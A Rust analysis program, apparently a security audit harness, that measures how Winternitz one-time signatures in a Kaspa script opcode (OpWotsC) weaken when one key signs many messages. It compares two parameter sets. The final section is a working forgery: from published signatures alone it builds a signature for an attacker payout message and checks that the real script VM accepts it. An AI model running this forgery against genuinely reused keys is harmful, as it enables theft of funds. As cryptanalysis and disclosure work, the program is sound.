use crate::wots::{CHAINS, MAX_DIGIT, SIGNATURE_SIZE, TARGET_SUM, WORD_SIZE, WotsKey, WotsTables, challenge_digits_w32, inc_be};
use kaspa_consensus_core::mass::ScriptUnits;
use kaspa_consensus_core::tx::PopulatedTransaction;
use kaspa_txscript::{EngineFlags, TxScriptEngine, caches::Cache, opcodes::codes, script_builder::ScriptBuilder};
use kaspa_consensus_core::hashing::sighash::SigHashReusedValuesUnsync;
use std::time::Instant;

/// Exact dynamic program counting the number of valid OpWotsC (w=32, l=52, TARGET_SUM=806)
/// challenge vectors d such that:
///   - for i in 0..51: min_digits[i] <= d[i] <= 31
///   - for i == 51:    d[51] in {0, 16} AND d[51] >= min_digits[51]
///   - sum(d) == 806
/// Returns (count_f64, work_bits = 256.0 - log2(count_f64)).
/// Note: every valid vector corresponds to an exact unique 256-bit digest (51*5 + 1 = 256 bits!),
/// so probability = count / 2^256, and expected trials = 2^256 / count -> work_bits = 256 - log2(count).
fn exact_envelope_bits_w32(min_digits: &[usize; CHAINS]) -> (f64, f64) {
    let mut dp = vec![0.0f64; TARGET_SUM + 1];
    dp[0] = 1.0;

    // Chains 0..51: each has domain 0..=31
    for i in 0..51 {
        let lo = min_digits[i];
        let mut next = vec![0.0f64; TARGET_SUM + 1];
        for s in 0..=TARGET_SUM {
            let v = dp[s];
            if v == 0.0 {
                continue;
            }
            let max_d = MAX_DIGIT.min(TARGET_SUM - s);
            if lo <= max_d {
                for d in lo..=max_d {
                    next[s + d] += v;
                }
            }
        }
        dp = next;
    }

    // Chain 51: domain is strictly {0, 16} (1 remaining digest bit shifted by 4)
    let lo51 = min_digits[51];
    let mut count = 0.0f64;
    for &d in &[0usize, 16usize] {
        if d >= lo51 && d <= TARGET_SUM {
            count += dp[TARGET_SUM - d];
        }
    }
    let bits = if count > 0.0 { 256.0 - count.log2() } else { f64::INFINITY };
    (count, bits)
}

/// Exact DP for script-level KOC2 (w=16, l=64, TARGET_SUM=480) for direct apples-to-apples comparison.
fn exact_envelope_bits_w16(min_digits: &[usize; 64]) -> f64 {
    let target = 480usize;
    let mut dp = vec![0.0f64; target + 1];
    dp[0] = 1.0;
    for &lo in min_digits.iter() {
        let mut next = vec![0.0f64; target + 1];
        for s in 0..=target {
            let v = dp[s];
            if v == 0.0 {
                continue;
            }
            let max_d = 15usize.min(target - s);
            if lo <= max_d {
                for d in lo..=max_d {
                    next[s + d] += v;
                }
            }
        }
        dp = next;
    }
    if dp[target] > 0.0 { 256.0 - dp[target].log2() } else { f64::INFINITY }
}

fn sample_w16_digits(seed_idx: u8, sig_idx: usize) -> [usize; 64] {
    let mut counter: u64 = 0;
    loop {
        let mut h = blake3::Hasher::new();
        h.update(b"koc2-w16-compare");
        h.update(&[seed_idx]);
        h.update(&(sig_idx as u64).to_le_bytes());
        h.update(&counter.to_le_bytes());
        let dig = *h.finalize().as_bytes();
        let mut d = [0usize; 64];
        let mut sum = 0usize;
        for i in 0..32 {
            d[2 * i] = (dig[i] >> 4) as usize;
            d[2 * i + 1] = (dig[i] & 0x0f) as usize;
            sum += d[2 * i] + d[2 * i + 1];
        }
        if sum == 480 {
            return d;
        }
        counter += 1;
    }
}

pub fn run_forge() {
    println!("=== PASS 3: OpWotsC (w=32, l=52) MULTI-WITNESS KEY REUSE & LIVE FORGERY ===");
    let tables = WotsTables::new(5);

    // 1. Single-seed detailed curve (seed = 0x5a repeated, matching Dec 3 18/1!)
    println!("\n--- 1. Seed 0x5a*32 Envelope Curve (k = 1..=24 published signatures) ---");
    let seed5a = [0x5au8; 32];
    let key5a = WotsKey::from_seed(&tables, &seed5a);
    let mut published_sigs: Vec<(Vec<u8>, [usize; CHAINS])> = Vec::new();
    for i in 0..24 {
        let msg: [u8; 32] = *blake3::hash(format!("wotsc-pay-{i}").as_bytes()).as_bytes();
        let (sig, digits, _) = key5a.sign(&tables, &msg);
        published_sigs.push((sig, digits));
    }

    // Check k=1 exact sanity (must be 256.0 bits)
    let (cnt1, bits1) = exact_envelope_bits_w32(&published_sigs[0].1);
    println!("  Sanity k=1: count={cnt1:.1}, work={bits1:.6} bits (exact theory = 256.000000)");
    assert!((bits1 - 256.0).abs() < 1e-9);

    // Best pair among 24 signatures (276 pairs)
    let mut best_pair = (0usize, 0usize, f64::INFINITY);
    for a in 0..24 {
        for b in (a + 1)..24 {
            let mut mins = [0usize; CHAINS];
            for c in 0..CHAINS {
                mins[c] = published_sigs[a].1[c].min(published_sigs[b].1[c]);
            }
            let (_, bits) = exact_envelope_bits_w32(&mins);
            if bits < best_pair.2 {
                best_pair = (a, b, bits);
            }
        }
    }
    println!("  Easiest pair among 24 signatures (seed 0x5a): ({}, {}) at {:.2} bits", best_pair.0, best_pair.1, best_pair.2);

    // Cumulative envelope k = 1..=24
    let mut env_min = [MAX_DIGIT; CHAINS];
    let mut env_source = [0usize; CHAINS]; // which published signature gave the minimum on each chain
    let mut forge_k = 0usize;
    let mut forge_mins = [MAX_DIGIT; CHAINS];
    let mut forge_sources = [0usize; CHAINS];
    let mut forge_bits = f64::INFINITY;

    for k in 1..=24 {
        for c in 0..CHAINS {
            if published_sigs[k - 1].1[c] < env_min[c] {
                env_min[c] = published_sigs[k - 1].1[c];
                env_source[c] = k - 1;
            }
        }
        let (_, bits) = exact_envelope_bits_w32(&env_min);
        if matches!(k, 1 | 2 | 3 | 4 | 5 | 6 | 7 | 8 | 9 | 10 | 12 | 16 | 20 | 24) {
            let sum_min: usize = env_min.iter().sum();
            println!("  k={k:2}: sum(min_d)={sum_min:3}, work={bits:6.2} bits");
        }
        if forge_k == 0 && bits <= 18.0 {
            forge_k = k;
            forge_mins = env_min;
            forge_sources = env_source;
            forge_bits = bits;
        }
    }

    // 2. 40-seed sweep comparing OpWotsC (w=32, l=52) vs KOC2 (w=16, l=64)
    println!("\n--- 2. 40-Seed Crossing Sweep: OpWotsC (w=32, l=52) vs KOC2 (w=16, l=64) ---");
    let ks_report = [2usize, 3, 4, 6, 8, 12, 16, 24];
    let mut w32_by_k: Vec<Vec<f64>> = vec![Vec::new(); 25];
    let mut w16_by_k: Vec<Vec<f64>> = vec![Vec::new(); 25];
    let thresholds = [40.0f64, 32.0, 24.0, 20.0];
    let mut w32_cross: Vec<Vec<usize>> = vec![Vec::new(); thresholds.len()];
    let mut w16_cross: Vec<Vec<usize>> = vec![Vec::new(); thresholds.len()];

    for s_idx in 0u8..40 {
        let seed = [s_idx.wrapping_add(1); 32];
        let k32 = WotsKey::from_seed(&tables, &seed);
        let mut min32 = [MAX_DIGIT; CHAINS];
        let mut min16 = [15usize; 64];
        let mut crossed32 = [false; 4];
        let mut crossed16 = [false; 4];

        for k in 1..=24 {
            let msg: [u8; 32] = *blake3::hash(format!("sweep-s{s_idx}-m{k}").as_bytes()).as_bytes();
            let (_, d32, _) = k32.sign(&tables, &msg);
            for c in 0..CHAINS {
                min32[c] = min32[c].min(d32[c]);
            }
            let (_, b32) = exact_envelope_bits_w32(&min32);
            w32_by_k[k].push(b32);
            for (ti, &th) in thresholds.iter().enumerate() {
                if !crossed32[ti] && b32 <= th {
                    crossed32[ti] = true;
                    w32_cross[ti].push(k);
                }
            }

            let d16 = sample_w16_digits(s_idx, k);
            for c in 0..64 {
                min16[c] = min16[c].min(d16[c]);
            }
            let b16 = exact_envelope_bits_w16(&min16);
            w16_by_k[k].push(b16);
            for (ti, &th) in thresholds.iter().enumerate() {
                if !crossed16[ti] && b16 <= th {
                    crossed16[ti] = true;
                    w16_cross[ti].push(k);
                }
            }
        }
    }

    let stats = |v: &mut Vec<f64>| -> (f64, f64, f64) {
        v.sort_by(|a, b| a.partial_cmp(b).unwrap());
        (v[0], v[v.len() / 2], v[v.len() - 1])
    };
    println!("  k  | OpWotsC w=32 (min / med / max bits) | KOC2 w=16 (min / med / max bits)");
    for &k in &ks_report {
        let (a0, a1, a2) = stats(&mut w32_by_k[k]);
        let (b0, b1, b2) = stats(&mut w16_by_k[k]);
        println!("  {k:2} | {a0:6.2} / {a1:6.2} / {a2:6.2}              | {b0:6.2} / {b1:6.2} / {b2:6.2}");
    }
    println!("\n  Threshold crossings (40 seeds, k needed to reach <= threshold bits):");
    for (ti, &th) in thresholds.iter().enumerate() {
        w32_cross[ti].sort();
        w16_cross[ti].sort();
        let med32 = w32_cross[ti].get(w32_cross[ti].len() / 2).copied().unwrap_or(0);
        let min32 = w32_cross[ti].first().copied().unwrap_or(0);
        let max32 = w32_cross[ti].last().copied().unwrap_or(0);
        let med16 = w16_cross[ti].get(w16_cross[ti].len() / 2).copied().unwrap_or(0);
        let min16 = w16_cross[ti].first().copied().unwrap_or(0);
        let max16 = w16_cross[ti].last().copied().unwrap_or(0);
        println!(
            "  <= {th:4.1} bits: OpWotsC w=32: {}/40 crossed (min={min32}, med={med32}, max={max32}) | KOC2 w=16: {}/40 crossed (min={min16}, med={med16}, max={max16})",
            w32_cross[ti].len(), w16_cross[ti].len()
        );
    }

    // 3. LIVE FORGERY WITHOUT SECRET KEY -> VERIFIED BY REAL OpWotsC (0xdd) VM OPCODE!
    println!("\n--- 3. Live Forgery Without Secret Key -> Verified by Real OpWotsC (0xdd) VM ---");
    assert!(forge_k > 0, "Expected envelope to cross <= 18 bits within 24 sigs");
    let target_msg: [u8; 32] = *blake3::hash(b"FORGED-PAYOUT-TO-ATTACKER-WITHOUT-SECRET-KEY").as_bytes();
    println!(
        "  Using seed 0x5a's first k={forge_k} published signatures ONLY (envelope={forge_bits:.2} bits, ~{:.0} expected tries)...",
        2.0f64.powf(forge_bits)
    );

    // Extract public_seed ONLY from published_sigs[0] (never touching key5a.starts!)
    let pub_seed: [u8; 32] = published_sigs[0].0[..32].try_into().unwrap();
    let t0 = Instant::now();
    let mut counter = [0u8; 32];
    let mut attempts: u64 = 0;
    let mut sum_hits: u64 = 0;
    let forged_digits = loop {
        attempts += 1;
        let d = challenge_digits_w32(&tables, &pub_seed, &target_msg, &counter);
        let mut s = 0usize;
        for c in 0..CHAINS {
            s += d[c];
        }
        if s == TARGET_SUM {
            sum_hits += 1;
            let mut ok = true;
            for c in 0..CHAINS {
                if d[c] < forge_mins[c] {
                    ok = false;
                    break;
                }
            }
            if ok {
                break d;
            }
        }
        inc_be(&mut counter);
    };
    let elapsed_ms = t0.elapsed().as_secs_f64() * 1e3;

    // Construct the 1,728-byte forged signature purely by advancing published chain values!
    let mut forged_sig = Vec::with_capacity(SIGNATURE_SIZE);
    forged_sig.extend_from_slice(&pub_seed);
    for c in 0..CHAINS {
        let src_idx = forge_sources[c];
        let src_digit = published_sigs[src_idx].1[c];
        let src_word: [u8; WORD_SIZE] = published_sigs[src_idx].0[32 + c * 32..32 + (c + 1) * 32].try_into().unwrap();
        let advanced = tables.advance_chain(&pub_seed, src_word, c, src_digit, forged_digits[c]);
        forged_sig.extend_from_slice(&advanced);
    }
    forged_sig.extend_from_slice(&counter);
    assert_eq!(forged_sig.len(), SIGNATURE_SIZE);

    // Feed forged_sig into the REAL rusty-kaspa TxScriptEngine OpWotsC (0xdd) opcode!
    let script = ScriptBuilder::new()
        .add_data(&forged_sig).unwrap()
        .add_data(&target_msg).unwrap()
        .add_data(&key5a.public_key).unwrap()
        .add_op(codes::OpFalse).unwrap()
        .add_op(codes::OpWotsC).unwrap()
        .drain();
    let cache = Cache::new(0);
    let reused = SigHashReusedValuesUnsync::new();
    let mut vm = TxScriptEngine::<PopulatedTransaction<'_>, _>::from_script_with_script_units_limit(
        &script,
        &reused,
        &cache,
        ScriptUnits(200_000),
        EngineFlags::default(),
    )
    .with_pq_opcodes(true);
    let vm_res = vm.execute();
    let used_units = vm.used_script_units();

    println!(
        "  FORGED in {attempts} counter tries ({sum_hits} sum-806 hits) in {elapsed_ms:.2} ms!"
    );
    println!("  Forged counter (last 8B): {}", hex::encode(&counter[24..]));
    println!("  Target msg_hash:          {}", hex::encode(target_msg));
    println!("  Public key:               {}", hex::encode(key5a.public_key));
    println!("  Real rusty-kaspa OpWotsC (0xdd) VM result: {vm_res:?} (used_units={})", used_units.0);
    assert!(vm_res.is_ok(), "Forged witness MUST pass real OpWotsC verifier!");
}
